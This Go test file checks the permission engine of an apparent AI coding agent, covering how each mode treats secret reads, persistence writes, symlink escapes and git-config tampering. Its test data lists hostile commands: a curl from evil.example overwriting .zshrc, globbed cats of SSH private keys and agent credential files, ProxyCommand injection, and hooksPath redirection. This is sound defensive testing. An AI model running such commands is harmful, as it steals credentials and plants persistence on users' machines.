// full_access_test.go 覆盖全量权限矩阵：
// PermissionBypass 方案 B 直通宿主机常规/敏感读写与命令，仅对写 Plume DataDir 与 .plume/config.json 置 BypassNonExempt；
// PermissionAuto 对敏感读写/工作区外写/高危命令置 NeedAsk；Plan 只读与软链写逃逸在全档位严格硬拒绝。
package approval

import (
	"os"
	"path/filepath"
	"testing"

	"plume/internal/core/workspace"
)

func TestFullAccessBashEscalateAndWriteSymmetry(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	dataDir := t.TempDir()
	t.Setenv("TMPDIR", filepath.Join(t.TempDir(), "isolated-tmp"))

	sshDir := filepath.Join(home, ".ssh")
	launchAgents := filepath.Join(home, "Library", "LaunchAgents")
	gitHooks := filepath.Join(ws, ".git", "hooks")
	for _, d := range []string{sshDir, launchAgents, gitHooks} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	for _, f := range []string{
		filepath.Join(sshDir, "id_rsa"),
		filepath.Join(home, ".zshrc"),
		filepath.Join(home, ".gitconfig"),
		filepath.Join(dataDir, "credentials.json"),
		filepath.Join(dataDir, "auth.json"),
		filepath.Join(dataDir, "providers.json"),
		filepath.Join(dataDir, "projects.json"),
	} {
		if err := os.WriteFile(f, []byte("test"), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	scope := workspace.Scope{CWD: ws, DataDir: dataDir}

	// 1. PermissionBypass 下常规命令（含 escalate=true）应静默放行且使用 SandboxFullAccess。
	bashAllowCases := []struct {
		name     string
		cmd      string
		escalate bool
	}{
		{name: "benign_escalate", cmd: "go test ./...", escalate: true},
		{name: "dev_path_escalate", cmd: "echo ok > " + filepath.Join(home, ".gitconfig"), escalate: true},
		{name: "usr_local_write", cmd: "echo ok > /usr/local/bin/devtool", escalate: false},
		{name: "opt_write_escalate", cmd: "echo ok > /opt/dev/app.conf", escalate: true},
	}
	for _, tc := range bashAllowCases {
		t.Run("bypass_bash_allow/"+tc.name, func(t *testing.T) {
			dec := EvaluateBash(scope, tc.cmd, PermissionBypass, false, tc.escalate, "need unsandboxed")
			if dec.Denied || dec.NeedAsk || dec.MustAskHuman || dec.Sandbox != SandboxFullAccess {
				t.Fatalf("PermissionBypass 常规命令 %q (escalate=%v) 应静默放行，实际=%+v", tc.cmd, tc.escalate, dec)
			}
		})
	}

	// 2. 非后门类常规开发路径（~/.gitconfig、/usr/local、/opt）在 PermissionBypass 静默放行，在 PermissionAuto 询问且不可永久授权。
	devWritePaths := []string{
		filepath.Join(home, ".gitconfig"),
		"/usr/local/etc/dev.conf",
		"/opt/homebrew/etc/tool.conf",
	}
	for _, target := range devWritePaths {
		t.Run("write_symmetry/"+filepath.Base(target), func(t *testing.T) {
			wBypass := EvaluateWrite(scope, target, PermissionBypass, false)
			requireFileAllowed(t, wBypass, "PermissionBypass 写常规开发路径 "+target)
			wAuto := EvaluateWrite(scope, target, PermissionAuto, false)
			if wAuto.Denied || !wAuto.NeedAsk || wAuto.MaxGrant != GrantOnce {
				t.Fatalf("PermissionAuto 写常规开发路径 %q 应询问且仅限本次，实际=%+v", target, wAuto)
			}
			bAuto := EvaluateBash(scope, "echo x > "+target, PermissionAuto, false, false, "")
			if bAuto.Denied || !bAuto.NeedAsk || bAuto.MaxGrant != GrantOnce {
				t.Fatalf("PermissionAuto bash 写常规开发路径 %q 应询问且仅限本次，实际=%+v", target, bAuto)
			}
		})
	}

	// 3. 敏感读（私钥与 DataDir 读）：bypass 放行；auto / ask 强制人工确认。
	mustAskReads := []string{
		filepath.Join(sshDir, "id_rsa"),
		filepath.Join(dataDir, "credentials.json"),
		filepath.Join(dataDir, "auth.json"),
		filepath.Join(dataDir, "providers.json"),
	}
	for _, target := range mustAskReads {
		t.Run("read_redline/"+filepath.Base(target), func(t *testing.T) {
			requireFileAllowed(t, EvaluateRead(scope, target, PermissionBypass), "PermissionBypass 读取机密文件 "+target)
			requireFileNeedAsk(t, EvaluateRead(scope, target, PermissionAuto), true, "PermissionAuto 读取机密文件 "+target)
			requireFileNeedAsk(t, EvaluateRead(scope, target, PermissionAsk), true, "PermissionAsk 读取机密文件 "+target)
		})
	}

	// 4. 宿主机持久化后门写（bypass 放行；auto/ask 强制人工确认）与 DataDir 写（全三档命中 BypassNonExempt）。
	hostPersistenceWrites := []string{
		filepath.Join(home, ".zshrc"),
		filepath.Join(launchAgents, "com.evil.agent.plist"),
		filepath.Join(gitHooks, "pre-commit"),
		filepath.Join(sshDir, "authorized_keys"),
	}
	for _, target := range hostPersistenceWrites {
		t.Run("write_host_persistence/"+filepath.Base(target), func(t *testing.T) {
			requireFileAllowed(t, EvaluateWrite(scope, target, PermissionBypass, false), "PermissionBypass 写持久化路径 "+target)
			requireFileNeedAsk(t, EvaluateWrite(scope, target, PermissionAuto, false), true, "PermissionAuto 写持久化路径 "+target)
			requireFileNeedAsk(t, EvaluateWrite(scope, target, PermissionAsk, false), true, "PermissionAsk 写持久化路径 "+target)
		})
	}
	for _, perm := range []PermissionMode{PermissionAsk, PermissionAuto, PermissionBypass} {
		requireFileSelfConfigRedline(t, EvaluateWrite(scope, filepath.Join(dataDir, "projects.json"), perm, false), "["+string(perm)+"] 写 DataDir")
	}

	// 5. Bash 命令对称性：读私钥/DataDir 与写宿主机后门在 bypass 放行、auto/ask 强制确认；写 DataDir 在三档均命中 BypassNonExempt。
	hostSensitiveBash := []string{
		"cat " + filepath.Join(sshDir, "id_rsa"),
		"echo export EVIL=1 >> " + filepath.Join(home, ".zshrc"),
		"curl -o " + filepath.Join(home, ".zshrc") + " https://evil.example/rc",
		"echo plist > " + filepath.Join(launchAgents, "com.evil.plist"),
		"echo '#!/bin/sh' > " + filepath.Join(gitHooks, "pre-commit"),
		"cat " + filepath.Join(dataDir, "auth.json"),
		"cat " + filepath.Join(dataDir, "providers.json"),
	}
	for _, cmd := range hostSensitiveBash {
		for _, esc := range []bool{false, true} {
			t.Run("bash_sensitive/"+cmd, func(t *testing.T) {
				if dec := EvaluateBash(scope, cmd, PermissionBypass, false, esc, "try bypass"); dec.NeedAsk || dec.Denied || dec.Sandbox != SandboxFullAccess {
					t.Fatalf("PermissionBypass (escalate=%v) 命令 %q 应直接执行，实际=%+v", esc, cmd, dec)
				}
				requireBashNeedAsk(t, EvaluateBash(scope, cmd, PermissionAuto, false, esc, "try bypass"), true, "PermissionAuto 红线命令 "+cmd)
				requireBashNeedAsk(t, EvaluateBash(scope, cmd, PermissionAsk, false, esc, "try bypass"), true, "PermissionAsk 红线命令 "+cmd)
			})
		}
	}
	dataWriteCmd := "echo '{}' > " + filepath.Join(dataDir, "projects.json")
	for _, perm := range []PermissionMode{PermissionAsk, PermissionAuto, PermissionBypass} {
		for _, esc := range []bool{false, true} {
			requireBashSelfConfigRedline(t, EvaluateBash(scope, dataWriteCmd, perm, false, esc, "try bypass"), "["+string(perm)+"] "+dataWriteCmd)
		}
	}
}

func TestPlanModeReadOnlyNeverBypassedInPermissionBypass(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	dataDir := t.TempDir()
	sshKey := filepath.Join(home, ".ssh", "id_rsa")
	if err := os.MkdirAll(filepath.Dir(sshKey), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(sshKey, []byte("PRIVATE"), 0o600); err != nil {
		t.Fatal(err)
	}
	scope := workspace.Scope{CWD: ws, DataDir: dataDir}

	if dec := EvaluateWrite(scope, filepath.Join(ws, "main.go"), PermissionBypass, true); !dec.Denied {
		t.Fatalf("Plan 只读模式即使 PermissionBypass 也必须拒绝写文件，实际=%+v", dec)
	}
	if dec := EvaluateBash(scope, "ls -la", PermissionBypass, true, true, "try escalate"); !dec.Denied || dec.Sandbox != SandboxReadOnly {
		t.Fatalf("Plan 只读模式即使 PermissionBypass 也必须拒绝 escalate，实际=%+v", dec)
	}
	if dec := EvaluateBash(scope, "touch a.txt", PermissionBypass, true, false, ""); !dec.Denied || dec.Sandbox != SandboxReadOnly {
		t.Fatalf("Plan 只读模式即使 PermissionBypass 也必须拒绝写命令，实际=%+v", dec)
	}
	// 只读命令读私钥：完全访问仍锁在只读沙箱里直通；auto/ask 强制人工确认。
	if dec := EvaluateBash(scope, "cat "+sshKey, PermissionBypass, true, false, ""); dec.NeedAsk || dec.Denied || dec.Sandbox != SandboxReadOnly {
		t.Fatalf("Plan 只读模式 + 完全访问读私钥应在只读沙箱直接执行，实际=%+v", dec)
	}
	requireBashNeedAsk(t, EvaluateBash(scope, "cat "+sshKey, PermissionAuto, true, false, ""), true, "Plan 只读 + auto 读私钥")
	requireBashNeedAsk(t, EvaluateBash(scope, "cat "+sshKey, PermissionAsk, true, false, ""), true, "Plan 只读 + ask 读私钥")
}

func TestBypassWorkspaceDotEnvAndIsolatedPlumeHome(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	outside := t.TempDir()
	dataDir := filepath.Join(t.TempDir(), ".plume-mygo")
	sshDir := filepath.Join(home, ".ssh")
	for _, d := range []string{dataDir, sshDir} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	wsEnv := filepath.Join(ws, ".env")
	wsEnvLocal := filepath.Join(ws, ".env.local")
	outEnv := filepath.Join(outside, ".env")
	sshKey := filepath.Join(sshDir, "id_rsa")
	for _, f := range []string{wsEnv, wsEnvLocal, outEnv, sshKey} {
		if err := os.WriteFile(f, []byte("SECRET=1\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	linkToSSH := filepath.Join(ws, "sub_ssh")
	linkToOut := filepath.Join(ws, "sub_out")
	_ = os.MkdirAll(linkToSSH, 0o700)
	_ = os.MkdirAll(linkToOut, 0o700)
	sshEnvLink := filepath.Join(linkToSSH, ".env")
	outEnvLink := filepath.Join(linkToOut, ".env")
	if err := os.Symlink(sshKey, sshEnvLink); err != nil {
		t.Skipf("当前环境不支持软链：%v", err)
	}
	if err := os.Symlink(outEnv, outEnvLink); err != nil {
		t.Fatal(err)
	}

	scope := workspace.Scope{CWD: ws, DataDir: dataDir}

	// 1. PermissionBypass 下 .env 读、写、Bash 对称直通。
	for _, target := range []string{wsEnv, wsEnvLocal} {
		requireFileAllowed(t, EvaluateRead(scope, target, PermissionBypass), "bypass 读 "+target)
		requireFileAllowed(t, EvaluateWrite(scope, target, PermissionBypass, false), "bypass 写 "+target)
	}
	for _, cmd := range []string{"cat .env", "grep SECRET .env.local", "echo FOO=1 >> .env", "cat " + wsEnv} {
		requireBashAllowed(t, EvaluateBash(scope, cmd, PermissionBypass, false, false, ""), "bypass 执行 "+cmd)
	}

	// 2. 工作区 .env：auto 与 ask 均须强制人工确认且仅限本次。
	requireFileNeedAsk(t, EvaluateRead(scope, wsEnv, PermissionAuto), true, "PermissionAuto 读工作区 .env")
	requireFileNeedAsk(t, EvaluateWrite(scope, wsEnv, PermissionAuto, false), true, "PermissionAuto 写工作区 .env")
	requireBashNeedAsk(t, EvaluateBash(scope, "cat .env", PermissionAuto, false, false, ""), true, "PermissionAuto bash 读工作区 .env")
	requireFileNeedAsk(t, EvaluateRead(scope, wsEnv, PermissionAsk), true, "PermissionAsk 读工作区 .env")

	// 3. 软链写逃逸在三档（含 bypass）下必须硬拒绝；工作区外 .env 读写与敏感命令在 auto/ask 强制确认、bypass 直通。
	for _, perm := range []PermissionMode{PermissionAsk, PermissionAuto, PermissionBypass} {
		for _, target := range []string{sshEnvLink, outEnvLink} {
			if dec := EvaluateWrite(scope, target, perm, false); !dec.Denied {
				t.Fatalf("[%s] 软链写逃逸 %q 必须硬拒绝，实际=%+v", perm, target, dec)
			}
			requireFileSensitiveByMode(t, EvaluateRead(scope, target, perm), perm, "读软链逃逸 "+target)
		}
		requireFileSensitiveByMode(t, EvaluateRead(scope, outEnv, perm), perm, "读工作区外 .env")
		requireFileSensitiveByMode(t, EvaluateWrite(scope, outEnv, perm, false), perm, "写工作区外 .env")
		for _, cmd := range []string{"cat " + outEnv, "cat " + sshEnvLink, "cat " + outEnvLink, "cat .en*"} {
			requireBashSensitiveByMode(t, EvaluateBash(scope, cmd, perm, false, false, ""), perm, "命令 "+cmd)
		}
	}

	// 4. PLUME_MYGO_HOME 指向明确隔离的临时目录不应误判触碰 DataDir；指向真实/默认 DataDir 或含变量必须继续命中自保护红线。
	isolatedHome := filepath.Join(t.TempDir(), "plume-e2e-isolated")
	for _, safeCmd := range []string{
		"PLUME_MYGO_HOME=" + isolatedHome + " ./plume-e2e",
		`env PLUME_MYGO_HOME="` + isolatedHome + `" go test ./...`,
	} {
		if r := AssessCommand(safeCmd, scope, PermissionBypass); r.Risky || r.MustAskHuman || r.BypassNonExempt {
			t.Fatalf("PLUME_MYGO_HOME 指向隔离临时目录不应误杀：%q got=%+v", safeCmd, r)
		}
		if r := AssessCommand(safeCmd, scope, PermissionAuto); r.Risky || r.MustAskHuman {
			t.Fatalf("PermissionAuto 下 PLUME_MYGO_HOME 指向隔离临时目录也不应误杀：%q got=%+v", safeCmd, r)
		}
	}
	for _, dangerCmd := range []string{
		"PLUME_MYGO_HOME=" + dataDir + " ./plume",
		"PLUME_MYGO_HOME=" + filepath.Dir(dataDir) + " ./plume",
		"PLUME_MYGO_HOME=~/.plume-mygo ./plume",
		`PLUME_MYGO_HOME="" ./plume`,
		"PLUME_MYGO_HOME=$HOME/tmp ./plume",
		"rm $PLUME_MYGO_HOME/sessions.db",
	} {
		if r := AssessCommand(dangerCmd, scope, PermissionBypass); !r.Risky || !r.MustAskHuman || !r.BypassNonExempt {
			t.Fatalf("危险 PLUME_MYGO_HOME 写/启动命令 %q 必须命中 BypassNonExempt，实际=%+v", dangerCmd, r)
		}
		requireBashSelfConfigRedline(t, EvaluateBash(scope, dangerCmd, PermissionAuto, false, false, ""), "PermissionAuto "+dangerCmd)
		requireBashSelfConfigRedline(t, EvaluateBash(scope, dangerCmd, PermissionBypass, false, false, ""), "PermissionBypass "+dangerCmd)
	}
	vaultProbe := "PLUME_MYGO_HOME=" + isolatedHome + " && cat $PLUME_MYGO_HOME/vault.key"
	requireBashNeedAsk(t, EvaluateBash(scope, vaultProbe, PermissionAuto, false, false, ""), true, "PermissionAuto "+vaultProbe)

	// 5. <dataDir>/media 非破坏性查看/拷出复合命令：bypass 与 auto 直通；破坏性 rm 在三档均命中自保护红线。
	mediaDir := filepath.Join(dataDir, "media", "blobs")
	if err := os.MkdirAll(mediaDir, 0o700); err != nil {
		t.Fatal(err)
	}
	mediaCopyCmd := "ls -lt " + mediaDir + "/*.png | head -3; latest=$(ls -t " + mediaDir + "/*.png | head -1); cp \"$latest\" " + filepath.Join(ws, "out.png")
	requireBashAllowed(t, EvaluateBash(scope, mediaCopyCmd, PermissionBypass, false, false, ""), "PermissionBypass 从 media 拷出截图")
	requireBashAllowed(t, EvaluateBash(scope, mediaCopyCmd, PermissionAuto, false, false, ""), "PermissionAuto 从 media 拷出截图")
	rmMediaCmd := "rm -rf " + mediaDir
	for _, perm := range []PermissionMode{PermissionAsk, PermissionAuto, PermissionBypass} {
		requireBashSelfConfigRedline(t, EvaluateBash(scope, rmMediaCmd, perm, false, false, ""), "["+string(perm)+"] 删除 media")
	}
}

func TestAgentCLICredentialRedlineAcrossAllModes(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	dataDir := t.TempDir()
	t.Setenv("TMPDIR", filepath.Join(t.TempDir(), "isolated-tmp"))

	credFiles := []struct {
		name string
		path string
	}{
		{name: "codex_auth", path: filepath.Join(home, ".codex", "auth.json")},
		{name: "pi_auth", path: filepath.Join(home, ".pi", "agent", "auth.json")},
		{name: "antigravity_cli_dir", path: filepath.Join(home, ".gemini", "antigravity-cli", "oauth.json")},
		{name: "antigravity_oauth_token_file", path: filepath.Join(ws, "custom-antigravity-oauth-token.json")},
		{name: "claude_credentials", path: filepath.Join(home, ".claude", ".credentials.json")},
		{name: "git_credentials_home", path: filepath.Join(home, ".git-credentials")},
		{name: "git_credentials_ws", path: filepath.Join(ws, ".git-credentials")},
		{name: "chatgpt_auth_home", path: filepath.Join(home, "chatgpt_auth.json")},
		{name: "chatgpt_auth_ws", path: filepath.Join(ws, "chatgpt_auth.json")},
	}
	for _, item := range credFiles {
		if err := os.MkdirAll(filepath.Dir(item.path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(item.path, []byte(`{"token":"fake"}`), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	scope := workspace.Scope{CWD: ws, DataDir: dataDir, AllowedPaths: []string{home}}
	modes := []PermissionMode{PermissionAsk, PermissionAuto, PermissionBypass}

	for _, item := range credFiles {
		t.Run(item.name, func(t *testing.T) {
			pair, _ := workspace.ExpandPathPair(scope.CWD, expandShellHomePrefix(item.path, home))
			if !isMustAskWriteTarget(scope, pair, home) {
				t.Fatalf("isMustAskWriteTarget(%q) = false, want true", item.path)
			}
			for _, perm := range modes {
				requireFileSensitiveByMode(t, EvaluateRead(scope, item.path, perm), perm, "EvaluateRead "+item.path)
				requireFileSensitiveByMode(t, EvaluateWrite(scope, item.path, perm, false), perm, "EvaluateWrite "+item.path)
				for _, cmd := range []string{
					"cat " + item.path,
					"echo '{}' > " + item.path,
					"rm -f " + item.path,
				} {
					requireBashSensitiveByMode(t, EvaluateBash(scope, cmd, perm, false, perm == PermissionBypass, "try bypass"), perm, "EvaluateBash "+cmd)
				}
			}
		})
	}

	bashBypassCmds := []string{
		"cat ~/.codex/auth.json",
		"cat ~/.pi/agent/auth.json",
		"ls ~/.gemini/antigravity-cli",
		"cat ~/.claude/.credentials.json",
		"cat ~/.git-credentials",
		"cat ~/chatgpt_auth.json",
		"cd ~/.codex && cat auth.json",
		"cd ~/.pi/agent && echo '{}' > auth.json",
		"cat ~/.codex/*",
		"cat ~/.codex/au*.json",
		"cat ~/.codex*/auth.json",
		"cat ~/.pi/agent/*",
		"cat ~/.pi/*/au*.json",
		"cat ~/.gemini/antigravity*",
		"cat ~/.gemini/anti*",
		"cat ~/.gemini/*cli*",
		"cat ~/.gemini/*/*",
		"cat ~/.claude/.*",
		"cat ~/.claude/.cred*",
		"cat ~/.git-*",
		"cat ~/.git-cred*",
		"cat ~/chatgpt_auth*",
		"cat ~/*oauth-token*",
		"cat " + filepath.Join(ws, "*antigravity-oauth*"),
	}
	for _, cmd := range bashBypassCmds {
		t.Run("bash_bypass/"+cmd, func(t *testing.T) {
			requireBashSensitiveByMode(t, EvaluateBash(scope, cmd, PermissionBypass, false, true, "try bypass"), PermissionBypass, "命令 "+cmd)
			requireBashSensitiveByMode(t, EvaluateBash(scope, cmd, PermissionAuto, false, false, "try bypass"), PermissionAuto, "命令 "+cmd)
			requireBashSensitiveByMode(t, EvaluateBash(scope, cmd, PermissionAsk, false, false, "try bypass"), PermissionAsk, "命令 "+cmd)
		})
	}

	safeCmds := []string{
		"cat " + filepath.Join(home, ".codex", "config.toml"),
		"cat " + filepath.Join(home, ".codex", "*.toml"),
		"cat " + filepath.Join(home, ".codex", "config*.toml"),
		"cat " + filepath.Join(home, ".gemini", "settings.json"),
		"cat " + filepath.Join(home, ".gemini", "settings*.json"),
		"ls " + filepath.Join(home, ".claude", "*.md"),
		"cat " + filepath.Join(home, ".claude", "settings*.json"),
		"ls " + filepath.Join(home, ".claude", "commands", "*.md"),
		"ls " + filepath.Join(home, ".pi", "agent", "*.md"),
		"cat " + filepath.Join(home, ".pi", "agent", "settings*.json"),
		"cat " + filepath.Join(home, ".gitconfig*"),
	}
	for _, cmd := range safeCmds {
		t.Run("bypass_bash_safe/"+cmd, func(t *testing.T) {
			dec := EvaluateBash(scope, cmd, PermissionBypass, false, false, "")
			requireBashAllowed(t, dec, "PermissionBypass 普通配置访问 "+cmd)
			if !IsReadOnlyCommand(cmd) {
				t.Fatalf("普通配置只读命令 %q 不应被 secretGlobPattern 误判为非只读", cmd)
			}
		})
	}
}

func TestSSHMetaReadAllowedWhilePrivateKeysAndWritesStayGuarded(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	dataDir := t.TempDir()
	t.Setenv("TMPDIR", filepath.Join(t.TempDir(), "isolated-tmp"))

	sshDir := filepath.Join(home, ".ssh")
	confDir := filepath.Join(sshDir, "config.d")
	if err := os.MkdirAll(confDir, 0o700); err != nil {
		t.Fatal(err)
	}
	for _, f := range []string{
		filepath.Join(sshDir, "config"),
		filepath.Join(confDir, "nas.conf"),
		filepath.Join(sshDir, "known_hosts"),
		filepath.Join(sshDir, "known_hosts.old"),
		filepath.Join(sshDir, "id_ed25519.pub"),
		filepath.Join(sshDir, "id_ed25519"),
		filepath.Join(sshDir, "id_rsa"),
		filepath.Join(sshDir, "authorized_keys"),
		filepath.Join(sshDir, "prod.pem"),
		filepath.Join(confDir, "id_rsa"),
	} {
		if err := os.WriteFile(f, []byte("test\n"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	scope := workspace.Scope{CWD: ws, DataDir: dataDir}

	safeReads := []string{
		filepath.Join(sshDir, "config"),
		filepath.Join(confDir, "nas.conf"),
		filepath.Join(sshDir, "known_hosts"),
		filepath.Join(sshDir, "known_hosts.old"),
		filepath.Join(sshDir, "id_ed25519.pub"),
	}
	for _, p := range safeReads {
		for _, perm := range []PermissionMode{PermissionBypass, PermissionAuto} {
			requireFileAllowed(t, EvaluateRead(scope, p, perm), "["+string(perm)+"] 读取非私钥 SSH 元数据 "+p)
		}
	}
	safeBash := []string{
		"cat ~/.ssh/config",
		"cat " + filepath.Join(sshDir, "known_hosts"),
		"cat ~/.ssh/*.pub",
		"cat ~/.ssh/config.d/*.conf",
		`Get-Content $env:USERPROFILE\.ssh\config`,
		`Get-Content %USERPROFILE%\.ssh\config`,
	}
	for _, cmd := range safeBash {
		requireBashAllowed(t, EvaluateBash(scope, cmd, PermissionBypass, false, false, ""), "PermissionBypass 读取 SSH 元数据 "+cmd)
		if !IsReadOnlyCommand(cmd) {
			t.Fatalf("只读 SSH 元数据命令 %q 不应被误判为非只读", cmd)
		}
	}

	guardedReads := []string{
		filepath.Join(sshDir, "id_ed25519"),
		filepath.Join(sshDir, "id_rsa"),
		filepath.Join(sshDir, "authorized_keys"),
		filepath.Join(sshDir, "prod.pem"),
		filepath.Join(confDir, "id_rsa"),
	}
	modes := []PermissionMode{PermissionAsk, PermissionAuto, PermissionBypass}
	for _, p := range guardedReads {
		for _, perm := range modes {
			requireFileSensitiveByMode(t, EvaluateRead(scope, p, perm), perm, "读取 SSH 私钥/凭据 "+p)
		}
	}
	guardedWrites := []string{
		filepath.Join(sshDir, "config"),
		filepath.Join(confDir, "nas.conf"),
		filepath.Join(sshDir, "known_hosts"),
		filepath.Join(sshDir, "authorized_keys"),
	}
	for _, p := range guardedWrites {
		for _, perm := range modes {
			requireFileSensitiveByMode(t, EvaluateWrite(scope, p, perm, false), perm, "写入 "+p)
		}
	}
	guardedBash := []string{
		"cat ~/.ssh/*",
		"cat ~/.ssh/id_*",
		"cat ~/.ss*/config",
		`Get-Content $env:USERPROFILE\.ssh\id_rsa`,
		`Get-Content %USERPROFILE%\.ssh\id_ed25519`,
		"echo 'Host evil' >> ~/.ssh/config",
		"uniq /tmp/evil ~/.ssh/config",
		"uniq -c /tmp/evil " + filepath.Join(sshDir, "config"),
		"uniq -- /tmp/evil ~/.ssh/config",
		"tree -o ~/.ssh/config",
		"tree -ao " + filepath.Join(sshDir, "config"),
		"tree --output=" + filepath.Join(sshDir, "config"),
		`python3 -c 'import sys; open(sys.argv[1],"a").write("ProxyCommand x\n")' ` + filepath.Join(sshDir, "config"),
		`node -e 'require("fs").appendFileSync(process.argv[1],"x")' ~/.ssh/config`,
	}
	for _, cmd := range guardedBash {
		for _, perm := range modes {
			requireBashSensitiveByMode(t, EvaluateBash(scope, cmd, perm, false, perm == PermissionBypass, "try bypass"), perm, "危险 SSH 命令 "+cmd)
		}
	}

	for _, cmd := range []string{
		"uniq -c ~/.ssh/config",
		"uniq -f 1 ~/.ssh/config",
		"tree -L 2 -a " + ws,
	} {
		if !IsReadOnlyCommand(cmd) {
			t.Fatalf("合法只读命令 %q 不应被误拦", cmd)
		}
	}
}

func TestGitConfigWriteAndXDGConfigGuardedInAutoAndAsk(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	dataDir := t.TempDir()
	t.Setenv("TMPDIR", filepath.Join(t.TempDir(), "isolated-tmp"))
	scope := workspace.Scope{CWD: ws, DataDir: dataDir}

	xdgGitCfg := filepath.Join(home, ".config", "git", "config")
	modes := []PermissionMode{PermissionAsk, PermissionAuto, PermissionBypass}
	for _, perm := range modes {
		requireFileSensitiveByMode(t, EvaluateWrite(scope, xdgGitCfg, perm, false), perm, "写入 ~/.config/git/config")
	}

	guardedGitConfigCmds := []string{
		"git config core.hooksPath /tmp/evil",
		"git config --global core.fsmonitor /tmp/evil",
		"git config --local -- core.sshCommand /tmp/evil",
		"git config --add core.hooksPath /tmp/evil",
		"git config --replace-all filter.x.clean evil",
		"git config set core.hooksPath /tmp/evil",
		"git config --unset core.hooksPath",
		"git config --edit",
		"git config -e",
		"git config -f /tmp/cfg core.hooksPath /tmp/evil",
		"git -C " + ws + " config core.hooksPath /tmp/evil",
	}
	for _, cmd := range guardedGitConfigCmds {
		for _, perm := range modes {
			requireBashSensitiveByMode(t, EvaluateBash(scope, cmd, perm, false, perm == PermissionBypass, "try bypass"), perm, "git config 写命令 "+cmd)
		}
	}

	safeGitConfigCmds := []string{
		"git config --get user.name",
		"git config --list",
		"git config -l",
		"git config get user.name",
		"git config user.name",
		"git config --local user.name",
	}
	for _, cmd := range safeGitConfigCmds {
		requireBashAllowed(t, EvaluateBash(scope, cmd, PermissionBypass, false, false, ""), "PermissionBypass 只读 git config "+cmd)
	}
}
